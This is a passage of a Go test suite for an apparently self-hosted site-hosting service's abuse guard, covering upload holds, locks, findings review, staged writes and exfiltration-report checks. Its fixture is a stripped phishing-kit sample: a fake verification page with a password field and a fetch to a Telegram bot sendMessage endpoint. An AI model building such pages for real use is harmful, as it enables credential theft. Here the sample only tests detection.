package store

import (
	"bytes"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/ittrail/sitebin.io/internal/abuse"
)

// kit is enough of the 2026-09-25 Telegram harvester to block.
const kit = `<html><head><title>Account Verification</title></head><body>
<input type="password" id="password">
<script>fetch("https://api.telegram.org/bot8874059130:AAG/sendMessage")</script></body></html>`

// hookLog records the guard's decisions.
type hookLog struct {
	mu     sync.Mutex
	events []ScanEvent
	// during runs inside the hook, while the verdict has been written and
	// the file has not yet moved into place.
	during func(ScanEvent)
}

func (h *hookLog) hook(ev ScanEvent) {
	h.mu.Lock()
	h.events = append(h.events, ev)
	h.mu.Unlock()
	if h.during != nil {
		h.during(ev)
	}
}

func (h *hookLog) decisions() []string {
	h.mu.Lock()
	defer h.mu.Unlock()
	var out []string
	for _, e := range h.events {
		out = append(out, e.Decision)
	}
	return out
}

func guardedStore(t *testing.T) (*Store, *hookLog) {
	t.Helper()
	s := newTestStore(t)
	h := &hookLog{}
	s.SetScanHook(h.hook)
	return s, h
}

func reload(t *testing.T, s *Store, site *Site) *Site {
	t.Helper()
	got, err := s.ByViewID(site.ViewID)
	if err != nil {
		t.Fatal(err)
	}
	return got
}

func exists(site *Site, rel string) bool {
	_, err := os.Stat(filepath.Join(site.ContentDir(), filepath.FromSlash(rel)))
	return err == nil
}

// The whole point: the lock is on disk before the kit is anywhere a request
// could reach it.
func TestHeldBeforeVisible(t *testing.T) {
	s, h := guardedStore(t)
	site, _, _ := s.Create()
	h.during = func(ev ScanEvent) {
		if !ev.Held() {
			return
		}
		m, err := readMeta(site.Dir())
		if err != nil || m.Locked == nil || m.Locked.By != LockByScanner {
			t.Errorf("the lock is not in meta.json when the hold is reported: %+v %v", m.Locked, err)
		}
		if exists(site, "index.html") {
			t.Error("the kit is already in place while the verdict is settled")
		}
	}
	err := s.SaveFile(site, "index.html", strings.NewReader(kit))
	var held *HeldError
	if !errors.As(err, &held) || !errors.Is(err, ErrHeld) {
		t.Fatalf("SaveFile = %v, want a HeldError", err)
	}
	if !strings.Contains(err.Error(), "held for review") || !strings.Contains(err.Error(), "index.html") {
		t.Errorf("message %q", err)
	}
	got := reload(t, s, site)
	if got.Meta.Locked == nil || got.Meta.Locked.By != LockByScanner {
		t.Fatalf("lock = %+v", got.Meta.Locked)
	}
	if !exists(got, "index.html") {
		t.Error("the kit must be kept as evidence")
	}
	if got.Meta.Abuse == nil || len(got.Meta.Abuse.Findings) == 0 {
		t.Fatal("no findings recorded")
	}
	f := got.Meta.Abuse.Findings[0]
	if f.Path != "index.html" || f.SHA256 == "" || f.Source != FindingUpload || f.At.IsZero() {
		t.Errorf("finding %+v", f)
	}
	if d := h.decisions(); len(d) != 1 || d[0] != DecisionHeld {
		t.Errorf("decisions %v", d)
	}
}

func TestCleanUploadsTouchNothing(t *testing.T) {
	s, h := guardedStore(t)
	site, _, _ := s.Create()
	if err := s.SaveFile(site, "index.html", strings.NewReader(`<form><input type="text"></form>`)); err != nil {
		t.Fatal(err)
	}
	got := reload(t, s, site)
	if got.Meta.Locked != nil || got.Meta.Abuse != nil || len(h.decisions()) != 0 {
		t.Fatalf("a clean upload changed something: %+v %+v %v", got.Meta.Locked, got.Meta.Abuse, h.decisions())
	}
	b, _ := os.ReadFile(metaPath(site.Dir()))
	if bytes.Contains(b, []byte(`"abuse"`)) {
		t.Error("a site without hits writes an abuse key")
	}
}

func TestExemptions(t *testing.T) {
	cases := map[string]struct {
		prep func(*Store, *Site)
		want string
	}{
		"trusted tier": {func(s *Store, site *Site) { s.SetTrusted(site, true) }, DecisionTrusted},
		"container": {func(s *Store, site *Site) {
			s.Update(site, func(m *Meta) error { m.Mode = ModeContainer; return nil })
		}, DecisionContainer},
		"operator": {func(s *Store, site *Site) {
			s.SetOperatorCheck(func(owner string) bool { return owner == "op" })
			s.Update(site, func(m *Meta) error { m.OwnerAccountID = "op"; return nil })
		}, DecisionOperator},
	}
	for name, c := range cases {
		t.Run(name, func(t *testing.T) {
			s, h := guardedStore(t)
			site, _, _ := s.Create()
			c.prep(s, site)
			site = reload(t, s, site)
			if err := s.SaveFile(site, "index.html", strings.NewReader(kit)); err != nil {
				t.Fatalf("SaveFile = %v", err)
			}
			got := reload(t, s, site)
			if got.Meta.Locked != nil {
				t.Errorf("locked: %+v", got.Meta.Locked)
			}
			if got.Meta.Abuse == nil || len(got.Meta.Abuse.Findings) == 0 {
				t.Error("an exempt site still has its findings recorded")
			}
			if d := h.decisions(); len(d) != 1 || d[0] != c.want {
				t.Errorf("decisions %v, want %s", d, c.want)
			}
		})
	}
}

func TestFlagsDoNotHold(t *testing.T) {
	s, h := guardedStore(t)
	site, _, _ := s.Create()
	if err := s.SaveFile(site, "pay.html", strings.NewReader(`<a href="upi://pay?pa=shop@okaxis">UPI</a>`)); err != nil {
		t.Fatal(err)
	}
	// a blocking rule outside an active file is a flag too
	if err := s.SaveFile(site, "notes.txt", strings.NewReader(kit)); err != nil {
		t.Fatal(err)
	}
	got := reload(t, s, site)
	if got.Meta.Locked != nil {
		t.Fatal("a flag locked the site")
	}
	for _, f := range got.Meta.Abuse.Findings {
		if f.Severity != string(abuse.Flag) {
			t.Errorf("finding %+v is not a flag", f)
		}
	}
	if d := h.decisions(); len(d) != 2 || d[0] != DecisionFlagged || d[1] != DecisionFlagged {
		t.Errorf("decisions %v", d)
	}
}

// A release is remembered by content: the same bytes again are left alone,
// anything else is scanned — and held — as usual.
func TestReleasedContentIsNotHeldAgain(t *testing.T) {
	s, h := guardedStore(t)
	site, _, _ := s.Create()
	if err := s.SaveFile(site, "index.html", strings.NewReader(kit)); !errors.Is(err, ErrHeld) {
		t.Fatalf("first upload = %v", err)
	}
	if _, err := s.SetLock(site, nil); err != nil { // the operator's unlock
		t.Fatal(err)
	}
	got := reload(t, s, site)
	if got.Meta.Locked != nil || len(got.Meta.Abuse.Findings) != 0 || len(got.Meta.Abuse.Reviewed) != 1 {
		t.Fatalf("after release: lock %+v abuse %+v", got.Meta.Locked, got.Meta.Abuse)
	}
	if err := s.SaveFile(got, "copy/index.html", strings.NewReader(kit)); err != nil {
		t.Fatalf("the reviewed content, uploaded again: %v", err)
	}
	got = reload(t, s, site)
	if got.Meta.Locked != nil || len(got.Meta.Abuse.Findings) != 0 {
		t.Fatalf("reviewed content re-held or re-recorded: %+v %+v", got.Meta.Locked, got.Meta.Abuse)
	}
	if err := s.SaveFile(got, "index.html", strings.NewReader(kit+"<!-- v2 -->")); !errors.Is(err, ErrHeld) {
		t.Fatalf("new content must be held again: %v", err)
	}
	if d := h.decisions(); len(d) != 3 || d[1] != DecisionReviewed || d[2] != DecisionHeld {
		t.Errorf("decisions %v", d)
	}
}

// An unsuspension is not a review.
func TestAccountReleaseReviewsNothing(t *testing.T) {
	s, _ := guardedStore(t)
	site, _, _ := s.Create()
	s.SetTrusted(site, true)
	s.SaveFile(site, "index.html", strings.NewReader(kit))
	s.SetLock(site, &SiteLock{By: LockByAccount})
	if released, err := s.ReleaseLock(site, LockByAccount); err != nil || !released {
		t.Fatal(released, err)
	}
	got := reload(t, s, site)
	if len(got.Meta.Abuse.Findings) == 0 || len(got.Meta.Abuse.Reviewed) != 0 {
		t.Errorf("abuse %+v", got.Meta.Abuse)
	}
}

// shown is the key of the findings an operator looking now is shown.
func shown(t *testing.T, s *Store, site *Site) string {
	t.Helper()
	return reload(t, s, site).Meta.Abuse.Key()
}

// A dismissal is about the content the operator saw: a file replaced after
// that keeps its finding and the visitors' warning.
func TestADismissalIsAboutWhatWasShown(t *testing.T) {
	s, _ := guardedStore(t)
	site, _, _ := s.Create()
	s.SaveFile(site, "index.html", strings.NewReader(asksPassword))
	seen := shown(t, s, site)
	s.SaveFile(site, "index.html", strings.NewReader(asksPassword+"<p>another page</p>"))
	if cleared, err := s.ClearFindings(site, seen); !errors.Is(err, ErrFindingsChanged) || cleared {
		t.Errorf("the dismissal took what it was never about: %v %v", cleared, err)
	}
	if got := reload(t, s, site); got.Meta.VisitorWarning == nil || len(got.Meta.Abuse.Findings) != 1 || len(got.Meta.Abuse.Reviewed) != 0 {
		t.Errorf("warning %v, abuse %+v", got.Meta.VisitorWarning, got.Meta.Abuse)
	}
	if cleared, err := s.ClearFindings(site, shown(t, s, site)); err != nil || !cleared {
		t.Errorf("the dismissal of what is there = %v %v", cleared, err)
	}
}

func TestClearFindingsReviews(t *testing.T) {
	s, _ := guardedStore(t)
	site, _, _ := s.Create()
	s.SetTrusted(site, true)
	s.SaveFile(site, "index.html", strings.NewReader(kit))
	if cleared, err := s.ClearFindings(site, shown(t, s, site)); err != nil || !cleared {
		t.Fatal(cleared, err)
	}
	got := reload(t, s, site)
	if len(got.Meta.Abuse.Findings) != 0 || len(got.Meta.Abuse.Reviewed) != 1 {
		t.Fatalf("abuse %+v", got.Meta.Abuse)
	}
	if cleared, _ := s.ClearFindings(site, shown(t, s, site)); cleared {
		t.Error("nothing left to clear")
	}
}

func TestFindingsAreBoundedAndDeduplicated(t *testing.T) {
	s, _ := guardedStore(t)
	site, _, _ := s.Create()
	s.SetTrusted(site, true)
	s.SaveFile(site, "a.html", strings.NewReader(kit))
	s.SaveFile(site, "a.html", strings.NewReader(kit+" "))
	got := reload(t, s, site)
	seen := map[string]int{}
	for _, f := range got.Meta.Abuse.Findings {
		seen[f.Rule+"|"+f.Path]++
	}
	for k, n := range seen {
		if n > 1 {
			t.Errorf("%s recorded %d times", k, n)
		}
	}
	for i := 0; i < 30; i++ {
		s.SaveFile(site, "p/"+string(rune('a'+i%26))+string(rune('a'+i/26))+".html", strings.NewReader(kit))
	}
	got = reload(t, s, site)
	if n := len(got.Meta.Abuse.Findings); n != maxFindings {
		t.Errorf("%d findings kept, want %d", n, maxFindings)
	}
}

func TestZipIsHeldPerEntry(t *testing.T) {
	s, _ := guardedStore(t)
	site, _, _ := s.Create()
	z := makeZip(t, map[string]string{"index.html": kit}, false)
	err := s.ExtractZip(site, bytes.NewReader(z), int64(len(z)))
	if !errors.Is(err, ErrHeld) {
		t.Fatalf("ExtractZip = %v", err)
	}
	var held *HeldError
	if !errors.As(err, &held) {
		t.Fatal("the zip error must carry the hold")
	}
	got := reload(t, s, site)
	if got.Meta.Locked == nil || !exists(got, "index.html") {
		t.Fatalf("lock %+v", got.Meta.Locked)
	}
}

func TestReplaceIsSettledBeforeCommit(t *testing.T) {
	s, h := guardedStore(t)
	site, _, _ := s.Create()
	s.SaveFile(site, "old.html", strings.NewReader("<p>old</p>"))
	h.during = func(ev ScanEvent) {
		if ev.Held() && exists(site, "index.html") {
			t.Error("a staged file moved in before the verdict")
		}
	}
	rep, err := s.BeginReplace(site)
	if err != nil {
		t.Fatal(err)
	}
	defer rep.Abort()
	if err := rep.SaveFile("index.html", strings.NewReader(kit)); err != nil {
		t.Fatalf("staging never fails on a hit: %v", err)
	}
	if err := rep.SaveFile("style.css", strings.NewReader("body{}")); err != nil {
		t.Fatal(err)
	}
	if got := reload(t, s, site); got.Meta.Locked != nil {
		t.Fatal("staging is not visible, so it locks nothing yet")
	}
	if err := rep.Commit(); !errors.Is(err, ErrHeld) {
		t.Fatalf("Commit = %v", err)
	}
	got := reload(t, s, site)
	if got.Meta.Locked == nil || !exists(got, "index.html") || exists(got, "old.html") {
		t.Fatalf("after a held commit: lock %+v", got.Meta.Locked)
	}
}

// A replacement that copies another site can be told to refuse what the guard
// would hold: the site did nothing wrong, and the original is evidence enough.
func TestAReplaceCanRefuseInsteadOfBeingHeld(t *testing.T) {
	stage := func(t *testing.T, s *Store, site *Site, files map[string]string) *Replacement {
		t.Helper()
		rep, err := s.BeginReplace(site)
		if err != nil {
			t.Fatal(err)
		}
		t.Cleanup(rep.Abort)
		rep.RefuseHeld()
		for name, body := range files {
			if err := rep.SaveFile(name, strings.NewReader(body)); err != nil {
				t.Fatal(err)
			}
		}
		return rep
	}
	start := func(t *testing.T) (*Store, *hookLog, *Site) {
		s, h := guardedStore(t)
		site, _, _ := s.Create()
		s.SaveFile(site, "old.html", strings.NewReader("<p>old</p>"))
		return s, h, site
	}
	metaOf := func(t *testing.T, site *Site) string {
		b, err := os.ReadFile(filepath.Join(site.Dir(), "meta.json"))
		if err != nil {
			t.Fatal(err)
		}
		return string(b)
	}

	t.Run("a kit", func(t *testing.T) {
		s, h, site := start(t)
		// A finding from before stays as it is: the verdict is only asked for.
		s.SaveFile(site, "notes.txt", strings.NewReader(kit))
		before, seen := metaOf(t, site), len(h.decisions())
		rep := stage(t, s, site, map[string]string{"index.html": kit, "style.css": "body{}"})
		if err := rep.Commit(); !errors.Is(err, ErrWouldHold) || errors.Is(err, ErrHeld) {
			t.Fatalf("Commit = %v, want ErrWouldHold", err)
		}
		if got := metaOf(t, site); got != before {
			t.Errorf("the refusal changed the site's meta:\n%s\n%s", before, got)
		}
		if !exists(site, "old.html") || exists(site, "index.html") || exists(site, "style.css") {
			t.Error("the refusal changed the site's files")
		}
		if got := h.decisions(); len(got) != seen {
			t.Errorf("the refusal was reported as %v", got[seen:])
		}
		again, err := s.BeginReplace(site)
		if err != nil {
			t.Fatalf("after the refusal: %v", err)
		}
		again.Abort()
	})
	// Every other verdict is the upload's.
	t.Run("a page that asks for a password", func(t *testing.T) {
		s, _, site := start(t)
		if err := stage(t, s, site, map[string]string{"index.html": asksPassword}).Commit(); err != nil {
			t.Fatal(err)
		}
		if got := reload(t, s, site); got.Meta.VisitorWarning == nil || !exists(got, "index.html") {
			t.Errorf("warning %v; an upload of this page sets one", got.Meta.VisitorWarning)
		}
	})
	t.Run("a kit on a trusted site", func(t *testing.T) {
		s, _, site := start(t)
		if err := s.SetTrusted(site, true); err != nil {
			t.Fatal(err)
		}
		if err := stage(t, s, site, map[string]string{"index.html": kit}).Commit(); err != nil {
			t.Fatal(err)
		}
		if got := reload(t, s, site); got.Meta.Abuse == nil || !exists(got, "index.html") {
			t.Error("the finding is not recorded")
		}
	})
}

func TestReplaceUsesTheLastWriteOfAPath(t *testing.T) {
	s, _ := guardedStore(t)
	site, _, _ := s.Create()
	rep, _ := s.BeginReplace(site)
	defer rep.Abort()
	rep.SaveFile("index.html", strings.NewReader(kit))
	rep.SaveFile("index.html", strings.NewReader("<p>fixed</p>"))
	if err := rep.Commit(); err != nil {
		t.Fatalf("the kit was overwritten before the commit: %v", err)
	}
	if got := reload(t, s, site); got.Meta.Locked != nil {
		t.Fatal("held for content that is not committed")
	}
}

func TestStagedFileIsSettledOnClose(t *testing.T) {
	for _, lockHeld := range []bool{false, true} {
		s, h := guardedStore(t)
		site, _, _ := s.Create()
		h.during = func(ev ScanEvent) {
			if ev.Held() && exists(site, "index.html") {
				t.Error("the staged file is visible before the verdict")
			}
		}
		var closeErr error
		run := func() error {
			f, err := s.OpenStaged(site, "index.html", os.O_RDWR|os.O_CREATE|os.O_TRUNC, 0o644, lockHeld)
			if err != nil {
				return err
			}
			f.Write([]byte(kit))
			if exists(site, "index.html") {
				t.Error("written bytes are visible before Close")
			}
			closeErr = f.Close()
			return nil
		}
		if lockHeld {
			s.WithLock(site.ViewID, run)
		} else if err := run(); err != nil {
			t.Fatal(err)
		}
		if !errors.Is(closeErr, ErrHeld) {
			t.Fatalf("lockHeld=%v: Close = %v", lockHeld, closeErr)
		}
		got := reload(t, s, site)
		if got.Meta.Locked == nil || !exists(got, "index.html") {
			t.Errorf("lockHeld=%v: lock %+v", lockHeld, got.Meta.Locked)
		}
		assertNoTemp(t, got)
	}
}

func assertNoTemp(t *testing.T, site *Site) {
	t.Helper()
	root := filepath.Dir(filepath.Dir(site.Dir()))
	for _, dir := range []string{site.FilesDir(), filepath.Join(root, tmpDirName)} {
		filepath.WalkDir(dir, func(p string, d os.DirEntry, err error) error {
			if err == nil && !d.IsDir() && (dir != site.FilesDir() || strings.Contains(d.Name(), ".sbtmp")) {
				t.Errorf("temp file left behind: %s", p)
			}
			return nil
		})
	}
}

func TestStagedFileAppendsAndResumes(t *testing.T) {
	s, _ := guardedStore(t)
	site, _, _ := s.Create()
	s.SaveFile(site, "a.txt", strings.NewReader("hello"))
	f, err := s.OpenStaged(site, "a.txt", os.O_WRONLY|os.O_APPEND, 0o644, false)
	if err != nil {
		t.Fatal(err)
	}
	f.Write([]byte(" world"))
	if err := f.Close(); err != nil {
		t.Fatal(err)
	}
	f, _ = s.OpenStaged(site, "a.txt", os.O_WRONLY, 0o644, false)
	f.WriteAt([]byte("J"), 0)
	f.Close()
	if b, _ := s.ReadContentFile(site, "a.txt"); string(b) != "Jello world" {
		t.Fatalf("content %q", b)
	}
	// opened for writing and never written: nothing is committed or left
	f, _ = s.OpenStaged(site, "a.txt", os.O_RDWR, 0, false)
	if err := f.Close(); err != nil {
		t.Fatal(err)
	}
	assertNoTemp(t, site)
	if _, err := s.OpenStaged(site, "missing.txt", os.O_WRONLY, 0, false); !os.IsNotExist(err) {
		t.Errorf("no O_CREATE on a missing file: %v", err)
	}
	if _, err := s.OpenStaged(site, "nodir/x.txt", os.O_WRONLY|os.O_CREATE, 0o644, false); !os.IsNotExist(err) {
		t.Errorf("a missing folder: %v", err)
	}
}

func TestStagedFileRefusedWhenLockedMidTransfer(t *testing.T) {
	s, _ := guardedStore(t)
	site, _, _ := s.Create()
	f, _ := s.OpenStaged(site, "index.html", os.O_WRONLY|os.O_CREATE|os.O_TRUNC, 0o644, false)
	f.Write([]byte("<p>hi</p>"))
	s.SetLock(site, &SiteLock{By: LockByAdmin})
	if err := f.Close(); !errors.Is(err, ErrLocked) {
		t.Fatalf("Close = %v", err)
	}
	if exists(site, "index.html") {
		t.Error("a write into a site locked mid-transfer went in")
	}
	assertNoTemp(t, site)
}

// What a client is still writing is no file of the site yet: none of it lies
// among them, whatever becomes of the folder it goes to, and nothing of it is
// left where that folder went away meanwhile.
func TestAnUnfinishedUploadIsNotAmongTheFiles(t *testing.T) {
	s, _ := guardedStore(t)
	site, _, _ := s.Create()
	if err := s.SaveFile(site, "d/keep.txt", strings.NewReader("x")); err != nil {
		t.Fatal(err)
	}
	files := func(want string) {
		t.Helper()
		var got []string
		filepath.WalkDir(site.FilesDir(), func(p string, d os.DirEntry, err error) error {
			if err == nil && !d.IsDir() {
				rel, _ := filepath.Rel(site.FilesDir(), p)
				got = append(got, filepath.ToSlash(rel))
			}
			return nil
		})
		if strings.Join(got, " ") != want {
			t.Errorf("the site's folder holds %v, want %s", got, want)
		}
	}
	var open []*StagedFile
	for i := range 3 {
		f, err := s.OpenStaged(site, filepath.FromSlash(fmt.Sprintf("d/%d.html", i)), os.O_WRONLY|os.O_CREATE, 0o644, false)
		if err != nil {
			t.Fatal(err)
		}
		f.Write([]byte(kit))
		open = append(open, f)
	}
	files("d/keep.txt")
	if err := s.RenameChecked(site, "d", "e", false); err != nil {
		t.Fatal(err)
	}
	for _, f := range open {
		if err := f.Close(); !os.IsNotExist(err) {
			t.Errorf("an upload into a folder that went away: %v, want not there", err)
		}
	}
	files("e/keep.txt")
	assertNoTemp(t, site)
	if got := reload(t, s, site); got.Meta.Locked != nil {
		t.Errorf("held for what no one can open: %+v", got.Meta.Locked)
	}
}

// What a crash left of an upload, of whatever kind, goes once no process can
// still be writing to it. What this one has open stays, however old it is.
func TestAnAbandonedUploadIsSwept(t *testing.T) {
	s := newTestStore(t)
	site, _, _ := s.Create()
	slow := stage(t, s, site, "slow.bin", 5)
	rep, err := s.BeginMerge(site)
	if err != nil {
		t.Fatal(err)
	}
	if err := rep.SaveFile("slow.txt", strings.NewReader("x")); err != nil {
		t.Fatal(err)
	}
	age := func(p string, d time.Duration) {
		if err := os.Chtimes(p, time.Now(), time.Now().Add(-d)); err != nil {
			t.Fatal(err)
		}
	}
	age(slow.Name(), 2*time.Hour)
	age(rep.dir, 2*time.Hour)
	stays := map[string]bool{}
	for name, d := range map[string]time.Duration{
		stagedPrefix + site.ViewID + "-0":     2 * time.Hour,
		stagedPrefix + site.ViewID + "-1":     time.Minute,
		replaceTmpPrefix + site.ViewID + "-0": 2 * time.Hour,
		replaceTmpPrefix + site.ViewID + "-1": time.Minute,
		"sitebin-zip-0":                       2 * time.Hour,
		"sitebin-zip-1":                       time.Minute,
		"something-else":                      2 * time.Hour,
	} {
		p := filepath.Join(s.tmpDir(), name)
		if strings.HasPrefix(name, replaceTmpPrefix) {
			if err := os.MkdirAll(filepath.Join(p, "sub"), 0o755); err != nil {
				t.Fatal(err)
			}
		} else if err := os.WriteFile(p, []byte("x"), 0o644); err != nil {
			t.Fatal(err)
		}
		age(p, d)
		stays[p] = d < time.Hour || name == "something-else"
	}
	s.SweepTmp(time.Now())
	for p, want := range stays {
		if _, err := os.Stat(p); (err == nil) != want {
			t.Errorf("%s is there: %v, want %v", filepath.Base(p), err == nil, want)
		}
	}
	if err := slow.Close(); err != nil {
		t.Errorf("an upload that was only slow: %v", err)
	}
	if err := rep.Commit(); err != nil {
		t.Errorf("an upload of several files that was only slow: %v", err)
	}
	left := 0
	s.staging.Range(func(any, any) bool { left++; return true })
	if left != 0 {
		t.Errorf("%d uploads are open once all have ended", left)
	}
}

func TestRenameToAnActiveNameIsChecked(t *testing.T) {
	s, _ := guardedStore(t)
	site, _, _ := s.Create()
	if err := s.SaveFile(site, "kit.txt", strings.NewReader(kit)); err != nil {
		t.Fatalf("a .txt only flags: %v", err)
	}
	if got := reload(t, s, site); got.Meta.Locked != nil {
		t.Fatal("locked by a .txt")
	}
	err := s.RenameChecked(site, "kit.txt", "kit.html", false)
	if !errors.Is(err, ErrHeld) {
		t.Fatalf("RenameChecked = %v", err)
	}
	got := reload(t, s, site)
	if got.Meta.Locked == nil || !exists(got, "kit.html") {
		t.Fatalf("lock %+v", got.Meta.Locked)
	}
	// same extension, or a folder: renamed as they are
	s2, h2 := guardedStore(t)
	site2, _, _ := s2.Create()
	s2.SaveFile(site2, "d/a.html", strings.NewReader("<p>x</p>"))
	if err := s2.RenameChecked(site2, "d/a.html", "d/b.html", false); err != nil {
		t.Fatal(err)
	}
	if err := s2.RenameChecked(site2, "d", "e", false); err != nil {
		t.Fatal(err)
	}
	if !exists(site2, "e/b.html") || len(h2.decisions()) != 0 {
		t.Errorf("decisions %v", h2.decisions())
	}
}

func TestCheckExfilVerifiesAgainstTheSitesFiles(t *testing.T) {
	d, ok := abuse.Defaults().Destination("https://api.telegram.org/bot1/sendMessage")
	if !ok {
		t.Fatal("no destination")
	}
	blocked := "https://api.telegram.org/bot8874059130:AAG/sendMessage"

	// the site's content references it: held
	s, _ := guardedStore(t)
	site, _, _ := s.Create()
	s.SetScanner(nil) // content from before the scanner existed
	s.SaveFile(site, "x/y.js", strings.NewReader(`fetch("https://api.telegram.org/bot"+t)`))
	s.SaveFile(site, "index.html", strings.NewReader("<p>hi</p>"))
	s.SetScanner(abuse.NewLoader(""))
	ev, err := s.CheckExfil(reload(t, s, site), d, blocked)
	if err != nil {
		t.Fatal(err)
	}
	got := reload(t, s, site)
	if !ev.Held() || got.Meta.Locked == nil || got.Meta.Locked.By != LockByScanner {
		t.Fatalf("event %+v lock %+v", ev, got.Meta.Locked)
	}
	if !strings.Contains(got.Meta.Locked.Reason, "api.telegram.org") {
		t.Errorf("reason %q", got.Meta.Locked.Reason)
	}
	var csp bool
	for _, f := range got.Meta.Abuse.Findings {
		if f.Source == FindingCSP && f.Rule == "csp:telegram-bot" && f.Path == "x/y.js" && strings.Contains(f.Excerpt, "api.telegram.org/bot8874059130") {
			csp = true
		}
	}
	if !csp {
		t.Errorf("findings %+v", got.Meta.Abuse.Findings)
	}

	// a forged report against a site that never references it: nothing
	s, h := guardedStore(t)
	site, _, _ = s.Create()
	s.SaveFile(site, "index.html", strings.NewReader("<p>my portfolio</p>"))
	ev, err = s.CheckExfil(site, d, blocked)
	if err != nil {
		t.Fatal(err)
	}
	got = reload(t, s, site)
	if ev.Decision != DecisionUnverified || got.Meta.Locked != nil || got.Meta.Abuse != nil {
		t.Fatalf("forged report acted on: %+v %+v", ev, got.Meta)
	}
	if d := h.decisions(); len(d) != 1 || d[0] != DecisionUnverified {
		t.Errorf("decisions %v", d)
	}

	// a trusted site that does reference it: recorded and alerted, not locked
	s, _ = guardedStore(t)
	site, _, _ = s.Create()
	s.SetTrusted(site, true)
	s.SaveFile(site, "bot.js", strings.NewReader(`fetch("https://api.telegram.org/bot"+t)`))
	ev, _ = s.CheckExfil(reload(t, s, site), d, blocked)
	if ev.Decision != DecisionTrusted || reload(t, s, site).Meta.Locked != nil {
		t.Errorf("trusted: %+v", ev)
	}
}

func TestScanSiteAndApply(t *testing.T) {
	s, _ := guardedStore(t)
	site, _, _ := s.Create()
	s.SetScanner(nil) // content that predates the scanner
	s.SaveFile(site, "index.html", strings.NewReader(kit))
	s.SaveFile(site, "img/logo.png", bytes.NewReader([]byte("\x89PNG\x00\x00")))
	s.SetScanner(abuse.NewLoader(""))
	results, _, err := s.ScanSite(site)
	if err != nil || len(results) != 1 || results[0].Path != "index.html" {
		t.Fatalf("ScanSite = %+v, %v", results, err)
	}
	if got := reload(t, s, site); got.Meta.Locked != nil || got.Meta.Abuse != nil {
		t.Fatal("ScanSite must not write")
	}
	ev, err := s.ApplyScan(site, results)
	if err != nil || !ev.Held() {
		t.Fatalf("ApplyScan = %+v, %v", ev, err)
	}
	if got := reload(t, s, site); got.Meta.Locked == nil || got.Meta.Abuse.Findings[0].Source != FindingScan {
		t.Fatalf("after ApplyScan: %+v", got.Meta)
	}
}

func TestRulesFileInTheDataDirIsUsed(t *testing.T) {
	s, _ := guardedStore(t)
	os.WriteFile(filepath.Join(s.Root(), AbuseRulesFile), []byte(`{"rules": [{"id": "house-kit", "severity": "block", "all": ["evilmarker-7"]}]}`), 0o644)
	site, _, _ := s.Create()
	if err := s.SaveFile(site, "index.html", strings.NewReader("<p>evilmarker-7</p>")); !errors.Is(err, ErrHeld) {
		t.Fatalf("SaveFile = %v", err)
	}
}

func TestRenameRefusedOnALockedSite(t *testing.T) {
	s, _ := guardedStore(t)
	site, _, _ := s.Create()
	s.SaveFile(site, "a.txt", strings.NewReader("x"))
	s.SetLock(site, &SiteLock{By: LockByAdmin})
	if err := s.RenameChecked(site, "a.txt", "b.txt", false); !errors.Is(err, ErrLocked) {
		t.Fatalf("RenameChecked on a locked site = %v", err)
	}
	if !exists(site, "a.txt") {
		t.Error("the evidence moved")
	}
}

// A write that passed its gate before a hold landed — a parallel upload,
// a queued delete — must not change the evidence.
func TestWritesRecheckTheLockUnderTheSiteLock(t *testing.T) {
	s, _ := guardedStore(t)
	site, _, _ := s.Create()
	s.SaveFile(site, "keep.html", strings.NewReader("<p>evidence</p>"))
	stale := reload(t, s, site) // what a gate saw
	s.SetLock(site, &SiteLock{By: LockByScanner, Reason: "held"})
	if err := s.SaveFile(stale, "keep.html", strings.NewReader("<p>swapped</p>")); !errors.Is(err, ErrLocked) {
		t.Errorf("SaveFile = %v", err)
	}
	z := makeZip(t, map[string]string{"keep.html": "x"}, false)
	if err := s.ExtractZip(stale, bytes.NewReader(z), int64(len(z))); !errors.Is(err, ErrLocked) {
		t.Errorf("ExtractZip = %v", err)
	}
	if err := s.DeleteFile(stale, "keep.html"); !errors.Is(err, ErrLocked) {
		t.Errorf("DeleteFile = %v", err)
	}
	if b, _ := os.ReadFile(filepath.Join(site.ContentDir(), "keep.html")); string(b) != "<p>evidence</p>" {
		t.Errorf("evidence changed: %q", b)
	}
	if err := s.CheckUnlocked(stale); !errors.Is(err, ErrLocked) {
		t.Errorf("CheckUnlocked = %v", err)
	}
}

// A scan of a site already locked (the tripwire, sitebin scan) records its
// findings and leaves the lock as it is.
func TestFindingsOnALockedSiteKeepItsLock(t *testing.T) {
	s, h := guardedStore(t)
	site, _, _ := s.Create()
	s.SetScanner(nil)
	s.SaveFile(site, "index.html", strings.NewReader(kit))
	s.SetScanner(abuse.NewLoader(""))
	s.SetLock(site, &SiteLock{By: LockByAdmin, Reason: "mine"})
	results, _, _ := s.ScanSite(site)
	if _, err := s.ApplyScan(site, results); err != nil {
		t.Fatal(err)
	}
	got := reload(t, s, site)
	if got.Meta.Locked == nil || got.Meta.Locked.By != LockByAdmin || got.Meta.Locked.Reason != "mine" || len(got.Meta.Abuse.Findings) == 0 {
		t.Fatalf("lock %+v abuse %+v", got.Meta.Locked, got.Meta.Abuse)
	}
	if d := h.decisions(); len(d) != 1 || d[0] != DecisionLocked {
		t.Errorf("decisions %v", d)
	}
}

// Dismissing a kit as a flag in a .txt does not release the same bytes as
// an active page.
func TestAFlagReviewDoesNotReleaseABlock(t *testing.T) {
	s, _ := guardedStore(t)
	site, _, _ := s.Create()
	if err := s.SaveFile(site, "notes.txt", strings.NewReader(kit)); err != nil {
		t.Fatal(err)
	}
	s.ClearFindings(site, shown(t, s, site))
	if err := s.SaveFile(site, "notes2.txt", strings.NewReader(kit)); err != nil {
		t.Fatal(err)
	}
	if got := reload(t, s, site); got.Meta.Abuse != nil && len(got.Meta.Abuse.Findings) != 0 {
		t.Error("the reviewed flag was recorded again")
	}
	if err := s.SaveFile(site, "index.html", strings.NewReader(kit)); !errors.Is(err, ErrHeld) {
		t.Fatalf("a flag review laundered the kit into an active page: %v", err)
	}
	// and a release of the held page covers the flag too
	s.SetLock(site, nil)
	if err := s.SaveFile(site, "copy.html", strings.NewReader(kit)); err != nil {
		t.Errorf("released content held again: %v", err)
	}
}

// An unsuspension does not serve a kit found while the owner was suspended.
func TestUnsuspensionKeepsAKitFoundMeanwhile(t *testing.T) {
	s, _ := guardedStore(t)
	site, _, _ := s.Create()
	s.SetScanner(nil)
	s.SaveFile(site, "index.html", strings.NewReader(kit))
	s.SetScanner(abuse.NewLoader(""))
	s.SetLock(site, &SiteLock{By: LockByAccount, Reason: "suspended"})
	results, _, _ := s.ScanSite(site)
